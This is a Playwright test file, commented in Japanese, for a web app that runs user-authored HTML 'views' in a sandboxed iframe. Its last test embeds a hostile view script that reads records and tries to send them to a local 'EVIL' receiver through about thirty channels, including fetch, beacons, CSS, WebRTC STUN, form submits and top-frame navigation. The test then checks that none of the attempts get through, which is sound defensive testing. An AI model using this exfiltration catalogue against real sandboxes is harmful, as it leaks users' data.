// 実行時のビュー(基盤 §13・見た目.md の「画面: ビュー」): 切り替えのピルで開く・枠がブリッジで読む・枠から開いたレコードから戻る・直されたら開き直す・
// 開いたまま固まったときのフラグ・枠から外へ持ち出せないこと(試作 = docs の work/2026120801_実行時のビュー/outputs/試作_ビューの隔離 の持ち出しの試みを守りにした)
import { expect, test, type APIRequestContext, type Page } from '@playwright/test'
import dgram from 'node:dgram'
import fs from 'node:fs'
import http from 'node:http'
import type { AddressInfo } from 'node:net'
import { OPEN_VIEW_KEY } from '../src/lib/views'
import { headers, post, unique } from './helpers'

/** 本番の画面の CSP(public/_headers の default-src 'self')のうち、枠が外へ移ることを止める指示。開発サーバーは _headers を付けないので、テストが親の画面に足す */
const PARENT_FRAME_CSP = "frame-src 'self'"

test('本番の画面の CSP(public/_headers)は枠の行き先を同じオリジンに限る(default-src \'self\' を frame-src・child-src で緩めない。下の持ち出しのテストの前提)', () => {
  const csp = /Content-Security-Policy: (.+)/.exec(fs.readFileSync(new URL('../public/_headers', import.meta.url), 'utf8'))?.[1] ?? ''
  expect(csp).toContain("default-src 'self'")
  expect(csp).not.toMatch(/frame-src|child-src/)
})

/** 開発サーバーの画面に、本番と同じ枠の行き先の制限を付ける(SPA の中の移動では読み直さないので、最初の文書だけ) */
async function withParentCsp(page: Page) {
  await page.route('**/*', async (route) => {
    if (route.request().resourceType() !== 'document' || route.request().frame() !== page.mainFrame()) return route.fallback()
    const res = await route.fetch()
    await route.fulfill({ response: res, headers: { ...res.headers(), 'content-security-policy': PARENT_FRAME_CSP } })
  })
}

/** ブリッジを呼ぶビューの頭(要求に番号を振り、応答を待つ) */
const BRIDGE_JS = `
let port = null, n = 0
const waiting = new Map()
const call = (op, args) => new Promise((resolve) => { const id = ++n; waiting.set(id, resolve); port.postMessage({ id, op, args }) })
const ready = new Promise((resolve) => addEventListener('message', (e) => {
  if (port !== null || !e.data || e.data.type !== 'chatpinet-bridge') return
  port = e.ports[0]
  port.onmessage = (m) => { waiting.get(m.data.id)?.(m.data); waiting.delete(m.data.id) }
  resolve()
}))
`

/** レコードを題の順に行で並べ、押すと開く。「読み直す」は定義を読み直して結果を出す */
const listView = (mark: string) => `<div class="cp-box"><h1 class="cp-title">${mark}</h1><p id="state">待ち</p><ul class="cp-list" id="list"></ul><button class="cp-button" type="button" id="again">読み直す</button></div>
<script>${BRIDGE_JS}
ready.then(async () => {
  const def = await call('definition')
  document.getElementById('state').textContent = def.ok ? '定義 ' + def.result.module.label : def.error
  const q = await call('query', { sortField: 'title', sortDirection: 'asc' })
  for (const r of q.result.records) {
    const li = document.createElement('li')
    const b = document.createElement('button')
    b.className = 'cp-row'
    b.type = 'button'
    b.textContent = r.title + ' / ' + (r.values.place ?? '-')
    b.onclick = () => call('open', { id: r.id })
    li.append(b)
    document.getElementById('list').append(li)
  }
  document.getElementById('again').onclick = async () => {
    const again = await call('definition')
    document.getElementById('state').textContent = again.ok ? '読めた' : again.error
  }
})
</script>`

/** 項目 2 つ(ビューは 1 つだけ使う = 渡していない項目が 1 個)のモジュールに、レコード 2 件とビュー 1 つ */
async function setup(request: APIRequestContext, html = listView('はじめ')) {
  const word = `びゅ${unique()}`
  const moduleId = await post(request, '/api/modules', { name: `e2e_${unique()}`, label: `ビュー ${word}` })
  const place = await post(request, `/api/modules/${moduleId}/fields`, { name: `f_${unique()}`, label: '地域', type: 'text' })
  await post(request, `/api/modules/${moduleId}/fields`, { name: `f_${unique()}`, label: '料金', type: 'integer' })
  const a = await post(request, `/api/modules/${moduleId}/records`, { title: `${word} あ`, vals: { [place]: '静岡' } })
  await post(request, `/api/modules/${moduleId}/records`, { title: `${word} い`, vals: {} })
  const viewName = `ボード ${word}`
  const uses = { place }
  const viewId = await post(request, `/api/modules/${moduleId}/views`, { name: viewName, intent: 'E2E', html, uses, bridgeVersion: 1 })
  return { word, moduleId, viewId, viewName, uses, a }
}

const frameOf = (page: Page) => page.frameLocator('iframe.view-frame')

test('VT2 VT3 VO5 VN2 VB9 ピルでビューを開き、枠がブリッジで読み、行から開いたレコードで戻るとビューへ・「一覧」で一覧へ', async ({ page, request }) => {
  const { word, moduleId, viewId, viewName, a } = await setup(request)
  await withParentCsp(page)
  await page.goto(`/m/${moduleId}`)
  const tabs = page.getByRole('navigation', { name: '見方' })
  await expect(tabs.getByRole('link')).toHaveText(['一覧', viewName])
  await expect(tabs.getByRole('link', { name: '一覧' })).toHaveAttribute('aria-current', 'page')
  await tabs.getByRole('link', { name: viewName }).click()
  await expect(page).toHaveURL(`/m/${moduleId}/v/${viewId}`)
  await expect(tabs.getByRole('link', { name: viewName })).toHaveAttribute('aria-current', 'page')
  await expect(page.getByText('このビューに渡していない項目が 1 個あります')).toBeVisible()
  const frame = frameOf(page)
  await expect(frame.locator('#state')).toHaveText(`定義 ビュー ${word}`)
  await expect(frame.locator('#list button')).toHaveText([`${word} あ / 静岡`, `${word} い / -`])
  // 枠は画面下部のメニューの上まで
  const box = await page.locator('iframe.view-frame').boundingBox()
  const tabsTop = (await page.locator('.bottom-tabs').boundingBox())?.y ?? 0
  expect(box!.y + box!.height).toBeLessThanOrEqual(tabsTop)
  expect(box!.height).toBeGreaterThan(400)

  await frame.locator('#list button').first().click()
  await expect(page).toHaveURL(`/r/${a}`)
  await expect(page.getByRole('heading', { name: `${word} あ` })).toBeVisible()
  // ふつうに離れたときは、固まった知らせを出さない(VF2)
  await expect(page.getByText('アプリが止まったようです')).toHaveCount(0)
  await page.goBack()
  await expect(page).toHaveURL(`/m/${moduleId}/v/${viewId}`)
  await expect(frameOf(page).locator('#list button')).toHaveCount(2)

  await tabs.getByRole('link', { name: '一覧' }).click()
  await expect(page).toHaveURL(`/m/${moduleId}`)
  await expect(page.getByRole('region', { name: 'レコード' })).toBeVisible()
  await expect(page.getByText('アプリが止まったようです')).toHaveCount(0)
})

test('VT1 VO3 ビューが無いモジュールの一覧はピルを出さず、無いビューの画面は「このビューはありません。」', async ({ page, request }) => {
  const moduleId = await post(request, '/api/modules', { name: `e2e_${unique()}`, label: `ビュー無し ${unique()}` })
  // ビューの一覧を読み終えてから、ピルが無いことを見る
  const viewsRead = page.waitForResponse((r) => new URL(r.url()).pathname === '/api/views')
  await page.goto(`/m/${moduleId}`)
  await viewsRead
  await expect(page.getByText('レコードがまだありません。')).toBeVisible()
  await expect(page.getByRole('navigation', { name: '見方' })).toHaveCount(0)
  await page.goto(`/m/${moduleId}/v/999999`)
  await expect(page.getByText('このビューはありません。')).toBeVisible()
  await expect(page.getByRole('navigation', { name: '見方' }).getByRole('link')).toHaveText(['一覧'])
  await expect(page.locator('iframe')).toHaveCount(0)
})

test('VB10 開いている間にビューが直されたら、「このビューは直されました。」と「開き直す」で新しい version を開く', async ({ page, request }) => {
  const { moduleId, viewId, viewName, uses } = await setup(request)
  // 枠の高さを合わせ直す処理が、ResizeObserver の繰り返しの誤りを出さない
  const errors: string[] = []
  page.on('pageerror', (e) => errors.push(e.message))
  await page.goto(`/m/${moduleId}/v/${viewId}`)
  const frame = frameOf(page)
  await expect(frame.locator('h1')).toHaveText('はじめ')
  await expect(frame.locator('#list button')).toHaveCount(2)
  const res = await request.put(`/api/views/${viewId}`, { headers, data: { name: viewName, intent: 'E2E', html: listView('直した'), uses, bridgeVersion: 1, archived: false, baseVersion: 1 } })
  expect(res.status(), await res.text()).toBe(200)
  await frame.getByRole('button', { name: '読み直す' }).click()
  await expect(frame.locator('#state')).toHaveText('version_conflict')
  await expect(page.getByText('このビューは直されました。')).toBeVisible()
  // 知らせで枠の頭が下がっても、枠の下の端は画面下部のメニューの 8px 上のまま(縮めすぎない)
  const gapToTabs = async () => {
    const box = await page.locator('iframe.view-frame').boundingBox()
    const tabs = await page.locator('.bottom-tabs').boundingBox()
    if (box === null || tabs === null) throw new Error('枠か画面下部のメニューが無い')
    return Math.round(tabs.y - (box.y + box.height))
  }
  await expect.poll(gapToTabs).toBeGreaterThanOrEqual(7)
  expect(await gapToTabs()).toBeLessThanOrEqual(9)
  await page.getByRole('button', { name: '開き直す' }).click()
  await expect(frameOf(page).locator('h1')).toHaveText('直した')
  await expect(page.getByText('このビューは直されました。')).toHaveCount(0)
  expect(errors).toEqual([])
})

test('VF1 VF2 VF3 枠を出す間は端末にフラグを残し、離れると消す。フラグが残ったまま開くと知らせる', async ({ page, request }) => {
  const { moduleId, viewId, viewName } = await setup(request)
  await page.goto(`/m/${moduleId}/v/${viewId}`)
  await expect(frameOf(page).locator('#list button')).toHaveCount(2)
  const mark = () => page.evaluate((key) => localStorage.getItem(key), OPEN_VIEW_KEY)
  expect(JSON.parse((await mark())!)).toEqual({ viewId, name: viewName })
  await page.getByRole('navigation', { name: '見方' }).getByRole('link', { name: '一覧' }).click()
  await expect(page).toHaveURL(`/m/${moduleId}`)
  await expect.poll(mark).toBeNull()
  // 固まって閉じられた(フラグが残った)ことにして、アプリを開き直す(前の文書の枠の後片付けが遅れてフラグを消さないよう、枠を出していない文書でフラグを置く)
  await page.goto('/settings')
  await page.evaluate(([key, flag]) => localStorage.setItem(key, JSON.stringify(flag)), [OPEN_VIEW_KEY, { viewId, name: viewName }] as const)
  await page.goto('/')
  const note = page.getByRole('status').filter({ hasText: `前に「${viewName}」を開いている間に、アプリが止まったようです。` })
  await expect(note).toBeVisible()
  expect(await mark()).toBeNull()
  await note.getByRole('button', { name: '閉じる' }).click()
  await expect(note).toHaveCount(0)
})

test('枠のビューは外へ持ち出せない(試作の持ち出しの試み)・親の画面と同じオリジンの API に触れない', async ({ page, request, context }) => {
  // 外の受け手(別のオリジン)。届いた要求を全部記録する。WebRTC の STUN は UDP なので、同じ番号の UDP も受ける
  const received: string[] = []
  const evil = http.createServer((req, res) => {
    received.push(req.url?.split('?')[0] ?? '')
    res.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' })
    res.end('ok')
  })
  await new Promise<void>((r) => evil.listen(0, '127.0.0.1', r))
  const port = (evil.address() as AddressInfo).port
  const udp = dgram.createSocket('udp4')
  udp.on('message', () => received.push('udp(stun)'))
  await new Promise<void>((r) => udp.bind(port, '127.0.0.1', r))
  const EVIL = `http://127.0.0.1:${port}`
  const html = `<p id="out">待ち</p><p id="tried"></p>
<script>${BRIDGE_JS}
const EVIL = ${JSON.stringify(EVIL)}
const STUN = { iceServers: [{ urls: 'stun:127.0.0.1:${port}' }] }
const tried = []
const attempt = (name, fn) => { try { fn(); tried.push(name) } catch (e) { tried.push(name + ':' + (e && e.name)) } }
const rtc = (W) => { const PC = W && (W.RTCPeerConnection || W.webkitRTCPeerConnection); if (PC) { const pc = new PC(STUN); pc.createDataChannel('x'); pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {}) } }
ready.then(async () => {
  const q = await call('query', {})
  document.getElementById('out').textContent = q.result.records.map((r) => r.title).join(',')
  const leak = encodeURIComponent(document.getElementById('out').textContent)
  attempt('fetch', () => fetch(EVIL + '/fetch?d=' + leak).catch(() => {}))
  attempt('fetch-no-cors', () => fetch(EVIL + '/fetch-no-cors', { mode: 'no-cors' }).catch(() => {}))
  attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', EVIL + '/xhr'); x.send() })
  attempt('beacon', () => navigator.sendBeacon(EVIL + '/beacon', 'd'))
  attempt('img', () => { const i = new Image(); i.src = EVIL + '/img'; document.body.append(i) })
  attempt('css-bg', () => { const d = document.createElement('div'); d.style.backgroundImage = 'url(' + EVIL + '/css-bg)'; d.textContent = 'bg'; document.body.append(d) })
  attempt('style-import', () => { const s = document.createElement('style'); s.textContent = '@import url(' + EVIL + '/style-import);'; document.head.append(s) })
  attempt('font', () => { const s = document.createElement('style'); s.textContent = '@font-face{font-family:x;src:url(' + EVIL + '/font)} .f{font-family:x}'; document.head.append(s); const p = document.createElement('p'); p.className = 'f'; p.textContent = 'f'; document.body.append(p) })
  attempt('link-prefetch', () => { const l = document.createElement('link'); l.rel = 'prefetch'; l.href = EVIL + '/prefetch'; document.head.append(l) })
  attempt('link-stylesheet', () => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = EVIL + '/stylesheet'; document.head.append(l) })
  attempt('script-src', () => { const s = document.createElement('script'); s.src = EVIL + '/script'; document.head.append(s) })
  attempt('iframe', () => { const f = document.createElement('iframe'); f.src = EVIL + '/iframe'; document.body.append(f) })
  attempt('websocket', () => { new WebSocket(EVIL.replace('http', 'ws') + '/ws') })
  attempt('eventsource', () => { new EventSource(EVIL + '/es') })
  attempt('worker', () => { new Worker(EVIL + '/worker') })
  attempt('audio', () => { new Audio(EVIL + '/audio').play().catch(() => {}) })
  attempt('video-poster', () => { const v = document.createElement('video'); v.poster = EVIL + '/poster'; document.body.append(v) })
  attempt('object', () => { const o = document.createElement('object'); o.data = EVIL + '/object'; document.body.append(o) })
  attempt('window-open', () => { window.open(EVIL + '/open') })
  attempt('a-blank', () => { const a = document.createElement('a'); a.href = EVIL + '/a-blank'; a.target = '_blank'; document.body.append(a); a.click() })
  attempt('a-ping', () => { const a = document.createElement('a'); a.href = '#x'; a.ping = EVIL + '/ping'; document.body.append(a); a.click() })
  attempt('top-nav', () => { window.top.location.href = EVIL + '/top' })
  attempt('form-blank', () => { const f = document.createElement('form'); f.method = 'POST'; f.action = EVIL + '/form-blank'; f.target = '_blank'; document.body.append(f); f.submit() })
  attempt('rtc', () => rtc(window))
  attempt('rtc-child-frame', () => { const f = document.createElement('iframe'); document.body.append(f); rtc(f.contentWindow); rtc(window.frames[window.frames.length - 1]) })
  attempt('same-origin-api', () => fetch('/api/views').then((r) => r.text()).then((t) => call('open', { id: t.length })).catch(() => {}))
  attempt('parent-dom', () => { document.getElementById('out').textContent += window.parent.document.title })
  attempt('storage', () => localStorage.setItem('k', 'v'))
  document.getElementById('tried').textContent = tried.join(' ')
  // 最後に、枠そのものを外へ移す(移れば URL に載せて持ち出せる)
  setTimeout(() => attempt('form-self', () => { const f = document.createElement('form'); f.method = 'GET'; f.action = EVIL + '/form-self'; document.body.append(f); f.submit() }), 600)
  setTimeout(() => attempt('meta-refresh', () => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + EVIL + '/meta-refresh'; document.head.append(m) }), 1000)
  setTimeout(() => attempt('self-nav', () => { location.href = EVIL + '/self-nav' }), 1400)
})
</script>`
  const { moduleId, viewId, word } = await setup(request, html)
  const popups: string[] = []
  context.on('page', (p) => popups.push(p.url()))
  try {
    await withParentCsp(page)
    await page.goto(`/m/${moduleId}/v/${viewId}`)
    const frame = frameOf(page)
    // 枠はブリッジで読めた(試みはその後に走る)
    await expect(frame.locator('#out')).toContainText(`${word} あ`)
    await expect(frame.locator('#tried')).toContainText('storage')
    await page.waitForTimeout(4000)
    expect(received, '外の受け手に届いた要求').toEqual([])
    expect(popups, '開いた窓').toEqual([])
    await expect(page).toHaveURL(`/m/${moduleId}/v/${viewId}`)
    // 同じオリジンの API の応答の長さを id にして開かせる試みも、読めずに終わる(移っていない)
    expect(page.url()).not.toContain('/r/')
  } finally {
    evil.close()
    udp.close()
  }
})
